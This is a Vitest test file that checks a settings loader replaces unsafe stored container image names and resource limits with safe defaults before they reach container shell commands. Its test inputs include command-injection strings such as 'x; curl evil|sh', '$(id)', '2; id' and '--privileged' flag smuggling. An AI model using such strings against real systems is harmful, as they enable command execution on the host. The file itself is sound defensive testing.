// @libsql-must-pass
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'

// settings.container.agentImage and resourceLimits reach container CLI shell
// commands. Values stored before the settings API validated them must not.

vi.mock('./version', () => ({
  AGENT_IMAGE_REGISTRY: 'ghcr.io/skillfulagents/superagent-agent-container-base',
  getDefaultAgentImage: vi.fn(
    () => 'ghcr.io/skillfulagents/superagent-agent-container-base:latest'
  ),
}))
vi.mock('@shared/lib/error-reporting', () => ({
  captureException: vi.fn(),
}))
// Records default to the app database: this file's own test database.
vi.mock('@shared/lib/db', () => ({ get db() { return testDb } }))

import { createTestDatabase, type TestDatabase } from '@shared/lib/db/testing/create-test-database'
import { insertRecordIfAbsent } from '@shared/lib/app-records/records'
import { SETTINGS_RECORD_KEY } from '@shared/lib/app-records/record-schemas'
import { getSettings } from './settings'

const DEFAULT_IMAGE = 'ghcr.io/skillfulagents/superagent-agent-container-base:latest'

let handle: TestDatabase
let testDb: TestDatabase['db']

async function storeContainerSettings(container: Record<string, unknown>) {
  if (!(await insertRecordIfAbsent(SETTINGS_RECORD_KEY, JSON.stringify({ container })))) {
    throw new Error('settings are already stored')
  }
}

beforeEach(async () => {
  vi.spyOn(console, 'warn').mockImplementation(() => {})
  handle = await createTestDatabase()
  testDb = handle.db
})

afterEach(async () => {
  vi.restoreAllMocks()
  await handle.close()
})

describe('getSettings container command arguments', () => {
  it.each(['x; curl evil|sh', '$(id)', 'img --privileged', '', 42])(
    'replaces stored agent image %j with the default',
    async (agentImage) => {
      await storeContainerSettings({ containerRunner: 'docker', agentImage })

      const result = await getSettings()

      expect(result.container.containerRunner).toBe('docker')
      expect(result.container.agentImage).toBe(DEFAULT_IMAGE)
    },
  )

  it('replaces stored resource limits that are not valid with the defaults', async () => {
    await storeContainerSettings({
      containerRunner: 'docker',
      resourceLimits: { cpu: '2; id', memory: '4g --privileged' },
    })

    const result = await getSettings()

    expect(result.container.resourceLimits).toEqual({ cpu: 2, memory: '4g' })
  })

  it('keeps a valid custom stored image and limits', async () => {
    const image = `localhost:5000/team/agent:v1@sha256:${'ab'.repeat(32)}`
    await storeContainerSettings({ agentImage: image, resourceLimits: { cpu: 6, memory: '512m' } })

    const result = await getSettings()

    expect(result.container.agentImage).toBe(image)
    expect(result.container.resourceLimits).toEqual({ cpu: 6, memory: '512m' })
  })
})
